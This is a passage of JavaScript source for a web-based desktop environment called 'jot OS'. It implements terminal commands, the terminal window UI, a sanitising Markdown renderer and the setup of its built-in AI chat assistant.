      await openApp(args[0]);
      return 'opened ' + args[0];
    }
    if (cmd === 'close') {
      if (!args[0]) return 'usage: close <winId>';
      closeWindow(args[0]);
      return 'closed ' + args[0];
    }
    if (cmd === 'pkg') {
      const sub = (args[0] || 'list').toLowerCase();
      if (sub === 'install' && args[1]) { await installPackage(args[1], false); return 'installed ' + args[1]; }
      if (sub === 'remove' && args[1]) { uninstallPackage(args[1]); return 'removed ' + args[1]; }
      const inst = Array.from(installedPkgIds);
      for (const a of appLibrary.values()) if (!a.builtin) inst.push(a.id);
      const avail = WASM_BUILTIN.filter(b => !installedPkgIds.has(b.id)).map(b => b.id);
      return 'Installed: ' + (inst.join(', ') || '(none)') + '\nAvailable: ' + (avail.join(', ') || '(all installed)');
    }
    if (cmd === 'vol') {
      if (!sys()) return 'audio unavailable';
      if (!args[0]) { const a = sys().getAudioState(); return 'volume=' + a.volume + '% muted=' + a.muted + ' (' + a.sampleRate + ' Hz)'; }
      if (args[0] === 'mute') { sys().setMuted(true); renderVolumeUi(); return 'muted'; }
      if (args[0] === 'unmute') { sys().setMuted(false); renderVolumeUi(); return 'unmuted'; }
      const st = sys().setVolume(Number(args[0]));
      renderVolumeUi();
      return 'volume=' + st.volume + '% muted=' + st.muted;
    }
    if (cmd === 'theme') {
      if (!args[0]) return 'theme=' + currentTheme + ' (available: ' + THEMES.join(', ') + ')';
      return 'theme -> ' + setTheme(args[0]);
    }
    if (cmd === 'arrange') {
      const m = args[0] === 'cascade' ? 'cascade' : 'grid';
      arrangeWindows(m);
      return 'arranged windows (' + m + ')';
    }
    if (cmd === 'ai') {
      const sub = (args[0] || 'status').toLowerCase();
      if (sub === 'scan' || sub === 'status') {
        await refreshAiDiscovery();
        const lines = lastAiScan.discovered.map(d => (d.available ? '[OK] ' : '[--] ') + d.name.padEnd(24) + ' (' + d.cost + ') — ' + d.note);
        return 'Active AI: ' + (activeAiChoice.model || 'none') + '\n' + lines.join('\n');
      }
      if (sub === 'ask') {
        const q = args.slice(1).join(' ');
        if (!q) return 'usage: ai ask "<question>"';
        return await askAiChat(q);
      }
      return 'usage: ai [scan|status|ask "<prompt>"]';
    }
    if (cmd === 'devices' || cmd === 'hw') {
      const hw = await refreshDevices();
      return [
        'CPU:     ' + hw.cpu.cores + ' cores · ' + (hw.cpu.memoryGB ? hw.cpu.memoryGB + ' GB RAM · ' : '') + 'Wasm SIMD=' + hw.cpu.wasmSimd,
        'GPU:     ' + hw.display.gpu.api + ' · ' + hw.display.gpu.renderer,
        'Display: ' + hw.display.viewport + ' (screen ' + hw.display.screen + ', DPR ' + hw.display.dpr + ', ' + hw.display.fps + ' FPS)',
        'Audio:   ' + hw.audio.sampleRate + ' Hz · vol=' + hw.audio.volume + '% · muted=' + hw.audio.muted,
        'Input:   Keyboard + Pointer' + (hw.input.touch ? ' + Touch' : '') + ' · Gamepads=' + hw.input.gamepads.length,
        'Local:   ' + (hw.localLink.bridgeConnected ? 'Bridge ONLINE (' + hw.localLink.bridgePingMs + ' ms, ' + hw.localLink.bridgeModels.length + ' AIs)' : 'Bridge offline') + ' · Clipboard=' + hw.localLink.clipboardApi,
      ].join('\n');
    }
    if (cmd === 'local') {
      const hw = await refreshDevices();
      return 'Host: ' + hw.localLink.hostOrigin + ' | Bridge: ' + (hw.localLink.bridgeConnected ? 'CONNECTED (' + hw.localLink.bridgePingMs + ' ms)' : 'OFFLINE') +
        ' | Storage: ' + hw.localLink.storage.usageMB + '/' + hw.localLink.storage.quotaMB + ' MB | Clipboard: ' + hw.localLink.clipboardApi;
    }
    if (cmd === 'ipc') {
      const sub = (args[0] || 'status').toLowerCase();
      if (sub === 'grant') return 'granted ep0 token=' + grantIpcRoute(0, Number(args[1] || 0), Number(args[2] || 1));
      if (sub === 'revoke') return 'revoked ep0 (' + revokeIpcRoute(0) + ' tokens)';
      if (sub === 'forge') { const f = testForgedIpc(0); return 'forge refused=' + f.refused + ' total_refused=' + f.refusedCount + ' pmm_in_use=' + f.pmmInUse; }
      return 'IPC delivered=' + dk.num(DW.ipcDelivered) + ' refused=' + dk.num(DW.ipcRefused) + ' pmm_in_use=' + dk.num(DW.pmmInUse);
    }
    if (cmd === 'vault') {
      const sub = (args[0] || 'status').toLowerCase();
      if (sub === 'save') { const r = await saveVault(false); return r.ok ? 'SEALED sha256=' + r.sha256 : 'FAIL'; }
      if (sub === 'verify') { const r = await restoreVault(false); return r.ok ? 'VERIFIED sha256=' + r.sha256 : 'FAIL'; }
      if (sub === 'tamper') { const r = await tamperVaultAudit(); return 'tamper_rejected=' + r.rejected + ' bad=' + r.vaultBad; }
      return 'vault verified=' + lastVaultInfo.verified + ' sha256=' + (lastVaultInfo.sha256 || 'unsaved');
    }
    if (cmd === 'neofetch') {
      const hw = lastHwProbe || await refreshDevices();
      return [
        '  ╔═══╗  jot OS 4.15C (Autonomous Verified Desktop)',
        '  ║ ◈ ║  Theme:    ' + currentTheme + '  |  FPS: ' + deskFps + ' (' + deskDropped + ' dropped)',
        '  ╚═══╝  Kernel:   Wasm Microkernel (' + (dk ? dk.word(DW.digest).toString(16).padStart(16, '0') : '-') + ')',
        '         GPU/CPU:  ' + hw.cpu.cores + ' cores · ' + hw.display.gpu.renderer.slice(0, 42),
        '         AI Link:  ' + (activeAiChoice.model || 'Offline (run scripts/run_os_demo.ps1)'),
        '         Vault:    ' + (lastVaultInfo.verified ? 'SHA-256 Verified (' + lastVaultInfo.sha256.slice(0, 12) + '…)' : 'Ready'),
      ].join('\n');
    }
    return 'unknown command: ' + cmd + ' (try "help")';
  }

  async function runTerminalCommand(rawLine) {
    let line = String(rawLine || '').trim();
    if (!line) return '';
    // Handle output redirection: cmd > file
    let redirFile = '';
    const redirM = /^(.*?)\s*>\s*(\S+)\s*$/.exec(line);
    if (redirM) { line = redirM[1].trim(); redirFile = redirM[2].trim(); }
    // Handle simple pipe to grep: cmd | grep pattern
    const pipeParts = line.split('|').map(s => s.trim()).filter(Boolean);
    let out = await execSingleTermCmd(pipeParts[0] || '');
    for (let i = 1; i < pipeParts.length; i++) {
      const p = pipeParts[i].match(/(?:[^\s"]+|"[^"]*")+/g) || [];
      const pc = (p[0] || '').toLowerCase();
      if (pc === 'grep' && p[1]) {
        const needle = p[1].replace(/^"|"$/g, '').toLowerCase();
        out = out.split('\n').filter(l => l.toLowerCase().includes(needle)).join('\n');
      } else if (pc === 'wc') {
        const ls = out ? out.split('\n').length : 0;
        out = ls + ' lines, ' + out.length + ' bytes';
      } else if (pc === 'head') {
        out = out.split('\n').slice(0, Number(p[1]) || 8).join('\n');
      }
    }
    if (redirFile) {
      const target = vfsWrite(normPath(redirFile, termCwd), out);
      return 'wrote ' + out.length + ' B -> ' + target;
    }
    return out;
  }

  function openTerminalWindow() {
    const win = createOrFocusWindow({ id: 'terminal', appId: 'terminal', kind: 'native', title: 'Terminal', icon: '>_', w: 680, h: 430, x: 140, y: 92 });
    if (!win.bodyEl.dataset.wired) {
      win.bodyEl.dataset.wired = '1';
      let tmFontPx = 12.5;
      win.bodyEl.innerHTML =
        '<div class="app-toolbar tm-toolbar">' +
          '<button type="button" class="ghost xs ic-btn" id="tm-copy" title="Copy selected text (or full output if nothing selected)">' + icUi('copy', 12) + '<span>Copy</span></button>' +
          '<button type="button" class="ghost xs ic-btn" id="tm-paste" title="Paste clipboard into command line">' + icUi('paste', 12) + '<span>Paste</span></button>' +
          '<button type="button" class="ghost xs ic-btn" id="tm-save" title="Save terminal log to /home/Documents">' + icUi('save', 12) + '<span>Save Log</span></button>' +
          '<button type="button" class="ghost xs ic-btn" id="tm-clear" title="Clear terminal (Ctrl+L)">' + icUi('trash', 12) + '<span>Clear</span></button>' +
          '<span class="spacer"></span>' +
          '<span class="dim xs-note" id="tm-hint">Select + Ctrl+C to copy</span>' +
          '<button type="button" class="ghost xs" id="tm-fm" title="Smaller font">A−</button>' +
          '<button type="button" class="ghost xs" id="tm-fp" title="Larger font">A+</button>' +
        '</div>' +
        '<pre id="tm-out" class="tm-out" tabindex="0">jot OS Shell 4.16E — type "help", "neofetch", "verify /home/Apps/HelloWave.jots", "ls /apps", or "ai scan".\nTip: Drag to select any text &amp; press Ctrl+C (or right-click) to copy.\n</pre>' +
        '<form id="tm-form" class="tm-form"><span id="tm-prompt" class="tm-prompt">jot:/home$</span><input id="tm-in" type="text" autocomplete="off" spellcheck="false" placeholder="Command (Tab completes cmds & paths, ↑↓ history, Ctrl+L clear)…"></form>';
      const out = win.bodyEl.querySelector('#tm-out'), inp = win.bodyEl.querySelector('#tm-in'), prm = win.bodyEl.querySelector('#tm-prompt');

      const copyText = async (txt, label) => {
        if (!txt) return false;
        let ok = false;
        if (sys() && sys().copyToLocalClipboard) ok = await sys().copyToLocalClipboard(txt);
        if (!ok && navigator.clipboard && navigator.clipboard.writeText) {
          try { await navigator.clipboard.writeText(txt); ok = true; } catch {}
        }
        notify(ok ? ('📋 Copied ' + label + ' (' + txt.length + ' chars)') : 'Clipboard unavailable', ok ? 'ok' : '');
        return ok;
      };
      const getTermSelection = () => {
        const sel = window.getSelection ? window.getSelection() : null;
        if (!sel || sel.isCollapsed) return '';
        if (out.contains(sel.anchorNode) || out.contains(sel.focusNode)) return sel.toString();
        return '';
      };

      win.bodyEl.querySelector('#tm-copy').onclick = () => {
        const sel = getTermSelection();
        copyText(sel || out.textContent, sel ? 'selection' : 'terminal output');
      };
      win.bodyEl.querySelector('#tm-paste').onclick = async () => {
        const txt = sys() ? await sys().readFromLocalClipboard() : null;
        if (txt !== null) {
          const clean = txt.replace(/\r?\n/g, ' ');
          const pos = inp.selectionStart ?? inp.value.length;
          inp.value = inp.value.slice(0, pos) + clean + inp.value.slice(inp.selectionEnd ?? pos);
          inp.focus();
          notify('📥 Pasted into command line', 'ok');
        } else notify('Clipboard read denied — press Ctrl+V directly in the prompt', '');
      };
      win.bodyEl.querySelector('#tm-save').onclick = async () => {
        const p = vfsWrite('/home/Documents/terminal_' + new Date().toTimeString().slice(0, 5).replace(':', '') + '.txt', out.textContent);
        await saveVault(true);
        notify('💾 Saved log -> ' + p, 'ok');
      };
      win.bodyEl.querySelector('#tm-clear').onclick = () => { out.textContent = ''; inp.focus(); };
      win.bodyEl.querySelector('#tm-fm').onclick = () => { tmFontPx = Math.max(10, tmFontPx - 1); out.style.fontSize = tmFontPx + 'px'; };
      win.bodyEl.querySelector('#tm-fp').onclick = () => { tmFontPx = Math.min(18, tmFontPx + 1); out.style.fontSize = tmFontPx + 'px'; };

      // Right-click menu inside terminal output
      out.oncontextmenu = ev => {
        ev.preventDefault(); ev.stopPropagation();
        const sel = getTermSelection();
        showContextMenu(ev.clientX, ev.clientY, [
          { icon: '📋', label: sel ? 'Copy Selection' : 'Copy All Output', hint: 'Ctrl+C', action: () => copyText(sel || out.textContent, sel ? 'selection' : 'terminal output') },
          { icon: '⧉', label: 'Copy All Output', action: () => copyText(out.textContent, 'all output') },
          { icon: '📥', label: 'Paste to Command Line', hint: 'Ctrl+V', action: () => win.bodyEl.querySelector('#tm-paste').click() },
          { sep: true },
          { icon: '🧹', label: 'Clear Terminal', hint: 'Ctrl+L', action: () => { out.textContent = ''; inp.focus(); } },
        ]);
      };

      // Click anywhere in terminal output (when not drag-selecting text) or prompt bar -> focus command input immediately
      out.addEventListener('click', () => {
        if (!getTermSelection()) inp.focus();
      });
      win.bodyEl.querySelector('#tm-form').addEventListener('click', () => {
        if (document.activeElement !== inp) inp.focus();
      });

      // Allow Ctrl+C / Ctrl+Shift+C to copy when text is selected in #tm-out (without losing selection!)
      win.el.addEventListener('keydown', e => {
        if ((e.ctrlKey || e.metaKey) && e.key.toLowerCase() === 'c') {
          const sel = getTermSelection();
          if (sel) {
            // Let native copy execute AND mirror via Clipboard API for reliability
            setTimeout(() => copyText(sel, 'selection'), 0);
            return;
          }
        }
        if ((e.ctrlKey || e.metaKey) && e.key.toLowerCase() === 'l') {
          e.preventDefault();
          out.textContent = '';
          inp.focus();
          return;
        }
        // Typing while terminal output area has focus automatically focuses the command input
        if (document.activeElement !== inp && !e.ctrlKey && !e.metaKey && !e.altKey) {
          if (e.key.length === 1 || e.key === 'Backspace' || e.key === 'ArrowUp' || e.key === 'ArrowDown' || e.key === 'Enter' || e.key === 'Tab') {
            inp.focus();
          }
        }
      });

      // Only focus #tm-in on clicking the prompt bar, or clicking #tm-out without selecting text
      win.bodyEl.querySelector('#tm-form').addEventListener('click', () => inp.focus());
      out.addEventListener('mouseup', () => {
        const sel = window.getSelection ? window.getSelection().toString() : '';
        const hint = $('tm-hint');
        if (hint) hint.textContent = sel ? ('Selected ' + sel.length + ' chars · Ctrl+C to copy') : 'Select + Ctrl+C to copy';
      });
      out.addEventListener('dblclick', () => {
        const hint = $('tm-hint');
        const sel = window.getSelection ? window.getSelection().toString() : '';
        if (hint && sel) hint.textContent = 'Selected ' + sel.length + ' chars · Ctrl+C to copy';
      });

      inp.onkeydown = e => {
        if ((e.ctrlKey || e.metaKey) && e.key.toLowerCase() === 'c') {
          const sel = getTermSelection() || (inp.selectionEnd > inp.selectionStart ? inp.value.slice(inp.selectionStart, inp.selectionEnd) : '');
          if (!sel) {
            e.preventDefault();
            out.textContent += '\n' + prm.textContent + ' ' + inp.value + '^C\n';
            inp.value = '';
            out.scrollTop = out.scrollHeight;
          }
          return;
        }
        if (e.key === 'ArrowUp' && termHistory.length) {
          e.preventDefault();
          termHistIdx = Math.max(0, termHistIdx - 1);
          inp.value = termHistory[termHistIdx] || '';
        } else if (e.key === 'ArrowDown') {
          e.preventDefault();
          termHistIdx = Math.min(termHistory.length, termHistIdx + 1);
          inp.value = termHistory[termHistIdx] || '';
        } else if (e.key === 'Tab') {
          e.preventDefault();
          const rawVal = inp.value;
          const mTok = rawVal.match(/^(.*\s)?(\S*)$/);
          const prefix = (mTok && mTok[1]) || '';
          const tok = (mTok && mTok[2]) || '';
          if (!prefix.trim()) {
            const matches = TERM_CMDS.filter(c => c.startsWith(tok.toLowerCase()));
            if (matches.length === 1) inp.value = matches[0] + ' ';
            else if (matches.length > 1) { out.textContent += '\n' + matches.join('  ') + '\n'; out.scrollTop = out.scrollHeight; }
          } else {
            const firstCmd = prefix.trim().split(/\s+/)[0].toLowerCase();
            if (firstCmd === 'open' || firstCmd === 'pkg') {
              const appIds = [...NATIVE_APPS.map(a => a.id), ...WASM_BUILTIN.map(a => a.id)];
              const hit = appIds.find(a => a.startsWith(tok.toLowerCase()));
              if (hit) inp.value = prefix + hit;
            } else {
              // Complete VFS file/dir path
              const slashIdx = tok.lastIndexOf('/');
              const dirPart = slashIdx >= 0 ? tok.slice(0, slashIdx + 1) : '';
              const basePart = slashIdx >= 0 ? tok.slice(slashIdx + 1) : tok;
              const lookupDir = dirPart ? normPath(dirPart, termCwd) : termCwd;
              const listed = vfsList(lookupDir);
              const cands = [...listed.dirs.map(d => d + '/'), ...listed.files.map(f => f.name)];
              if (lookupDir === '/home' || dirPart === '/') cands.push('apps/', 'lib/');
              const hits = cands.filter(c => c.toLowerCase().startsWith(basePart.toLowerCase()));
              if (hits.length === 1) inp.value = prefix + dirPart + hits[0];
              else if (hits.length > 1) { out.textContent += '\n' + hits.join('  ') + '\n'; out.scrollTop = out.scrollHeight; }
            }
          }
        }
      };
      win.bodyEl.querySelector('#tm-form').onsubmit = async ev => {
        ev.preventDefault();
        const line = inp.value.trim();
        inp.value = '';
        if (!line) return;
        termHistory.push(line);
        termHistIdx = termHistory.length;
        if (line.toLowerCase() === 'clear') { out.textContent = ''; return; }
        out.textContent += '\n' + prm.textContent + ' ' + line + '\n';
        const res = await runTerminalCommand(line);
        if (res) out.textContent += res + '\n';
        prm.textContent = 'jot:' + termCwd + '$';
        out.scrollTop = out.scrollHeight;
      };
    }
    setTimeout(() => { const i = $('tm-in'); if (i) i.focus(); }, 20);
    return win;
  }

  // ---- 4. AI Assistant Chat + Linux-Style Package Manager + AI Engine Discovery --------------------------------
  const KEY_BIT_NAMES = {
    0: 'Left/A', 1: 'Right/D', 2: 'Up/W', 3: 'Down/S', 4: 'Space', 5: 'Enter',
    6: 'Z', 7: 'X', 8: '0', 9: '1', 10: '2', 11: '3', 12: '4', 13: '5', 14: '6', 15: '7', 16: '8', 17: '9',
    18: 'Backspace', 19: 'Esc',
  };

  function inferAppControls(source, fallbackDesc = '') {
    if (!source) return fallbackDesc || 'Keyboard & Mouse';
    const found = new Set();
    const re = /ui_key_(?:down|edge)\s*\([^,]+,\s*(?:[^,]+,\s*)?(\d+)\s*\)/g;
    let m;
    while ((m = re.exec(source)) !== null) {
      const k = KEY_BIT_NAMES[Number(m[1])];
      if (k) found.add(k);
    }
    if (/ui_ptr_down|ui_ptr_x|ui_button/.test(source)) found.add('Mouse/Click');
    return found.size ? Array.from(found).join(', ') : (fallbackDesc || 'Keyboard & Mouse');
  }

  function buildLiveOsContext() {
    const running = slots.filter(s => s.state > 0).map(s =>
      s.label + ' (slot #' + s.idx + ', ' + (s.state === 1 ? 'running' : 'paused') + ', controls: ' + inferAppControls(s.source) + ')'
    );
    const customApps = [];
    for (const a of appLibrary.values()) {
      if (!a.builtin) customApps.push(a.label + ' (installed custom app, controls: ' + inferAppControls(a.source) + ')');
    }
    const installedCatalog = WASM_BUILTIN.filter(b => installedPkgIds.has(b.id)).map(b => b.label + ' (' + b.desc + ')');
    const availableCatalog = WASM_BUILTIN.filter(b => !installedPkgIds.has(b.id)).map(b => b.label);
    const files = Object.keys(vfs).slice(0, 16);
    return [
      'You are the helpful, natural conversational AI assistant built into jot OS (a verified Wasm desktop OS).',
      'Reply naturally and concisely in the user\'s language (Japanese if the user writes in Japanese). Use clean Markdown when helpful. Never emit XML tool calls or <invoke> tags.',
      'Live jot OS state right now:',
      '- Running apps: ' + (running.length ? running.join('; ') : 'none'),
      '- Installed custom/AI apps: ' + (customApps.length ? customApps.join('; ') : 'none'),
      '- Installed catalog packages: ' + (installedCatalog.length ? installedCatalog.join('; ') : 'none'),
      '- Available catalog packages (installable via Packages tab): ' + (availableCatalog.join(', ') || 'all installed'),
      '- Open windows: ' + (Array.from(windows.values()).map(w => w.title).join(', ') || 'none'),
      '- Workspace files (/home): ' + (files.join(', ') || 'empty'),
      '- Theme: ' + currentTheme + ' · Active AI: ' + formatAiLabel(),
      'Built-in OS actions you can invoke directly at the end of a reply when the user asks you to build or install something:',
      '- To install an available catalog package (ids: breakout, synth, calc, music, starfighter), write a short friendly reply and put [[INSTALL_PKG: <id>]] on the last line.',
      '- To create, build, and install a new verified app or game requested by the user, write a short friendly 1-sentence confirmation and put [[BUILD_APP: <concise specification of the app/game>]] on the last line.',
      '- Only emit those tags when the user actually wants to install or build an app (never for questions like how to play or general chat).',
    ].join('\n');
  }

  function resolveSafeUrl(raw, baseRawUrl = '') {
    const s = String(raw || '').trim();
    if (!s) return '';
    if (/^https?:\/\//i.test(s)) return s;
    if (baseRawUrl && !/^(javascript|data|vbscript|file):/i.test(s)) {
      try { return new URL(s, baseRawUrl).href; } catch {}
    }
    return '';
  }

  function renderInlineMd(parent, text, opts = {}) {
    const refs = opts.refs || {};
    const onLink = opts.onLink || null;
    const baseRaw = opts.baseRawUrl || '';
    const baseLink = opts.baseLinkUrl || '';
    const re = /\[!\[([^\]]*)\]\(([^)\s]+)\)\]\(([^)\s]+)\)|!\[([^\]]*)\]\(([^)\s]+)\)|\[([^\]]+)\]\(([^)\s]+)\)|\[([^\]]+)\]\[([^\]]*)\]|`([^`]+)`|\*\*([^*]+)\*\*|\*([^*\n]+)\*/g;
    const src = String(text || '');
    let last = 0, m;
    while ((m = re.exec(src)) !== null) {
      if (m.index > last) parent.appendChild(document.createTextNode(src.slice(last, m.index)));
      if (m[2] && m[3]) {
        // Linked badge/image [![alt](img)](href)
        const imgUrl = resolveSafeUrl(m[2], baseRaw);
        const href = resolveSafeUrl(m[3], baseLink);
        const a = document.createElement('a');
        a.className = 'md-link';
        if (href) { a.href = href; a.target = '_blank'; a.rel = 'noopener noreferrer'; }
        if (href && onLink) a.onclick = ev => { ev.preventDefault(); onLink(href); };
        if (imgUrl) {
          const img = document.createElement('img');
          img.src = imgUrl; img.alt = m[1] || ''; img.loading = 'lazy';
          img.className = /badge|shield|actions\/workflows/i.test(imgUrl) ? 'md-badge' : 'md-img';
          a.appendChild(img);
        } else a.textContent = m[1] || href;
        parent.appendChild(a);
      } else if (m[5]) {
        // Standalone image ![alt](img)
        const imgUrl = resolveSafeUrl(m[5], baseRaw);
        if (imgUrl) {
          const img = document.createElement('img');
          img.src = imgUrl; img.alt = m[4] || ''; img.loading = 'lazy';
          img.className = /badge|shield|actions\/workflows/i.test(imgUrl) ? 'md-badge' : 'md-img';
          parent.appendChild(img);
        } else parent.appendChild(document.createTextNode(m[4] || ''));
      } else if (m[6] && m[7]) {
        // Standard link [label](url)
        const href = resolveSafeUrl(m[7], baseLink);
        const a = document.createElement('a');
        a.className = 'md-link';
        a.textContent = m[6];
        if (href) {
          a.href = href; a.target = '_blank'; a.rel = 'noopener noreferrer';
          if (onLink) a.onclick = ev => { ev.preventDefault(); onLink(href); };
        }
        parent.appendChild(a);
      } else if (m[8]) {
        // Reference-style link [label][id]
        const key = (m[9] || m[8]).toLowerCase();
        const href = resolveSafeUrl(refs[key] || '', baseLink);
        if (href) {
          const a = document.createElement('a');
          a.className = 'md-link'; a.textContent = m[8]; a.href = href; a.target = '_blank'; a.rel = 'noopener noreferrer';
          if (onLink) a.onclick = ev => { ev.preventDefault(); onLink(href); };
          parent.appendChild(a);
        } else parent.appendChild(document.createTextNode(m[0]));
      } else if (m[10]) {
        const c = document.createElement('code'); c.textContent = m[10]; parent.appendChild(c);
      } else if (m[11]) {
        const b = document.createElement('strong'); b.textContent = m[11]; parent.appendChild(b);
      } else if (m[12]) {
        const em = document.createElement('em'); em.textContent = m[12]; parent.appendChild(em);
      }
      last = re.lastIndex;
    }
    if (last < src.length) parent.appendChild(document.createTextNode(src.slice(last)));
  }

  function renderSafeMarkdown(text, opts = {}) {
    const frag = document.createDocumentFragment();
    const rawLines = String(text || '').replace(/\r\n/g, '\n').split('\n');
    const refs = {};
    const lines = [];
    for (const l of rawLines) {
      const rm = l.match(/^\s*\[([^\]]+)\]:\s*(\S+)/);
      if (rm) { refs[rm[1].toLowerCase()] = rm[2]; continue; }
      lines.push(l);
    }
    const mdOpts = { ...opts, refs };
    let i = 0;
    while (i < lines.length) {
      const line = lines[i];
      if (line.trim().startsWith('```')) {
        const lang = line.trim().slice(3).trim();
        const codeLines = [];
        i++;
        while (i < lines.length && !lines[i].trim().startsWith('```')) { codeLines.push(lines[i]); i++; }
        i++;
        const codeTxt = codeLines.join('\n');
        if (opts.codeActions) {
          const wrap = document.createElement('div'); wrap.className = 'chat-code-wrap';
          const bar = document.createElement('div'); bar.className = 'chat-code-bar';
          const lSpan = document.createElement('span'); lSpan.className = 'dim'; lSpan.textContent = lang || 'code';
          const acts = document.createElement('div'); acts.className = 'wasm-foot-btns';
          const cpB = document.createElement('button'); cpB.type = 'button'; cpB.className = 'ghost xs'; cpB.textContent = '📋 Copy';
          cpB.onclick = async () => {
            const ok = sys() && await sys().copyToLocalClipboard(codeTxt);
            notify(ok ? 'Copied code block' : 'Clipboard unavailable', ok ? 'ok' : '');
          };
          const edB = document.createElement('button'); edB.type = 'button'; edB.className = 'ghost xs'; edB.textContent = '▤ Editor';
          edB.onclick = () => {
            const isJots = lang.toLowerCase() === 'jots' || /^@unit\s+/m.test(codeTxt);
            const ext = isJots ? '.jots' : (lang.toLowerCase() === 'html' ? '.html' : (lang.toLowerCase() === 'md' ? '.md' : '.txt'));
            const dir = isJots ? '/home/Apps' : '/home/Documents';
            const fp = vfsWrite(dir + '/Snippet_' + (Object.keys(vfs).length + 1) + ext, codeTxt);
            openNotesWindow(fp);
          };
          acts.append(cpB, edB);
          if (/^@unit\s+/m.test(codeTxt)) {
            const rnB = document.createElement('button'); rnB.type = 'button'; rnB.className = 'good xs'; rnB.textContent = '▶ Verify & Run';
            rnB.onclick = () => {
              const unit = (/^@unit\s+(\S+)/m.exec(codeTxt) || ['', 'ai_snippet'])[1];
              const fp = vfsWrite('/home/Apps/' + unit + '.jots', codeTxt);
              runJotsFromPath(fp, codeTxt);
            };
            acts.appendChild(rnB);
          }
          bar.append(lSpan, acts);
          const pre = document.createElement('pre'); pre.className = 'chat-code';
          pre.textContent = codeTxt;
          wrap.append(bar, pre);
          frag.appendChild(wrap);
        } else {
          const pre = document.createElement('pre'); pre.className = 'chat-code';
          pre.textContent = codeTxt;
          frag.appendChild(pre);
        }
        continue;
      }
      if (/^\s*([-*_])\1{2,}\s*$/.test(line)) {
        const hr = document.createElement('hr'); hr.className = 'md-hr';
        frag.appendChild(hr); i++; continue;
      }
      if (/^#{1,6}\s+/.test(line)) {
        const lvl = (line.match(/^#+/) || ['#'])[0].length;
        const h = document.createElement('div');
        h.className = lvl === 1 ? 'md-h1' : lvl === 2 ? 'md-h2' : 'md-h3';
        renderInlineMd(h, line.replace(/^#{1,6}\s+/, ''), mdOpts);
        frag.appendChild(h);
        i++; continue;
      }
      if (/^\s*>\s?/.test(line)) {
        const bq = document.createElement('blockquote'); bq.className = 'md-quote';
        const qLines = [];
        while (i < lines.length && /^\s*>\s?/.test(lines[i])) { qLines.push(lines[i].replace(/^\s*>\s?/, '')); i++; }
        renderInlineMd(bq, qLines.join(' '), mdOpts);
        frag.appendChild(bq); continue;
      }
      if (/^\s*[-*•]\s+/.test(line) || /^\s*\d+\.\s+/.test(line)) {
        const ordered = /^\s*\d+\.\s+/.test(line);
        const ul = document.createElement(ordered ? 'ol' : 'ul'); ul.className = 'chat-ul';
        while (i < lines.length && (ordered ? /^\s*\d+\.\s+/.test(lines[i]) : /^\s*[-*•]\s+/.test(lines[i]))) {
          const li = document.createElement('li');
          renderInlineMd(li, lines[i].replace(ordered ? /^\s*\d+\.\s+/ : /^\s*[-*•]\s+/, ''), mdOpts);
          ul.appendChild(li); i++;
        }
        frag.appendChild(ul); continue;
      }
      if (line.includes('|') && i + 1 < lines.length && /^\s*\|?\s*[-:| ]+\|[-:| ]*$/.test(lines[i + 1])) {
        const tbl = document.createElement('table'); tbl.className = 'chat-tbl';
        const parseRow = r => r.trim().replace(/^\||\|$/g, '').split('|').map(c => c.trim());
        const thead = document.createElement('thead'), trH = document.createElement('tr');
        for (const cell of parseRow(line)) { const th = document.createElement('th'); renderInlineMd(th, cell, mdOpts); trH.appendChild(th); }
        thead.appendChild(trH); tbl.appendChild(thead);
        i += 2;
        const tbody = document.createElement('tbody');
        while (i < lines.length && lines[i].includes('|') && lines[i].trim()) {
          const tr = document.createElement('tr');
          for (const cell of parseRow(lines[i])) { const td = document.createElement('td'); renderInlineMd(td, cell, mdOpts); tr.appendChild(td); }
          tbody.appendChild(tr); i++;
        }
        tbl.appendChild(tbody); frag.appendChild(tbl); continue;
      }
      if (!line.trim()) { i++; continue; }
      const p = document.createElement('p'); p.className = 'chat-p';
      renderInlineMd(p, line, mdOpts);
      frag.appendChild(p);
      i++;
    }
    return frag;
  }

  function defaultChoiceForAi(d) {
    const m = d.model || '';
    if (m === 'cli:claude') return { provider: d.provider, model: m, submodel: 'claude-opus-5-6', effort: 'high' };
    if (m === 'cli:codex') return { provider: d.provider, model: m, submodel: 'gpt-6.3-astra', effort: 'high' };
    if (m === 'cli:gemini') return { provider: d.provider, model: m, submodel: 'auto', effort: '' };
    return { provider: d.provider, model: m, submodel: '', effort: '' };
  }

  async function refreshAiDiscovery() {
    if (!sys()) return lastAiScan;
    if (aiCallInFlight) { renderAiHub(); return lastAiScan; }
    lastAiScan = await sys().scanAvailableAis();
    const firstAvail = lastAiScan.discovered.find(d => d.available && d.provider !== 'browser');
    if (firstAvail && (!activeAiChoice.model || !lastAiScan.discovered.some(d => d.model === activeAiChoice.model && d.available))) {
      activeAiChoice = defaultChoiceForAi(firstAvail);
    }
    renderAiHub();
    renderStatusBarPills();
    return lastAiScan;
  }

  function getActiveAiConfig() {
    if (activeAiChoice.model) {
      let key = '';
      try { key = sessionStorage.getItem('jot_os_byok_key_' + activeAiChoice.provider) || ''; } catch {}
      const isCli = activeAiChoice.provider === 'ollama' && activeAiChoice.model.startsWith('cli:');
      return {
        provider: activeAiChoice.provider,
        model: isCli ? activeAiChoice.model : (activeAiChoice.submodel || activeAiChoice.model),
        submodel: isCli ? (activeAiChoice.submodel || '') : '',
        effort: activeAiChoice.effort || '',
        apiKey: key,
        maxRounds: 5,
      };
    }
    return window.jotAiBridge ? window.jotAiBridge.readAiConfig() : { provider: 'ollama', model: '', submodel: '', effort: '', maxRounds: 5 };
  }

  function formatAiLabel(cfg = getActiveAiConfig()) {
    if (!cfg || !cfg.model) return 'None connected';
    const key = cfg.model.startsWith('cli:') ? cfg.model : cfg.provider;
    const list = AI_SUBMODELS[key] || [];
    const targetId = cfg.model.startsWith('cli:') ? (cfg.submodel || '') : cfg.model;
    const hit = list.find(m => m.v === targetId);
    const baseName = hit && hit.v ? hit.label : (cfg.submodel || cfg.model.replace(/^cli:/, ''));
    return cfg.effort ? (baseName + ' · ' + cfg.effort) : baseName;
  }

  async function askAiChat(question, includeHistory = true, signal = undefined) {
    const bridge = window.jotAiBridge;
    const cfg = getActiveAiConfig();
    if (signal) cfg.signal = signal;
    if (!bridge || !cfg.model) return 'No connected AI selected. Open the "⚙ AI Engines" tab to scan local AIs or enter a session API key.';
    aiCallInFlight = true;
    renderAiHub();
    try {
      const msgs = [{ role: 'system', content: buildLiveOsContext() }];
      if (includeHistory) {
        const recent = chatHistory.filter(m => (m.role === 'user' || m.role === 'assistant') && !m.typing).slice(-9);
        if (recent.length && recent[recent.length - 1].role === 'user' && recent[recent.length - 1].text === question) {
          recent.pop();
        }
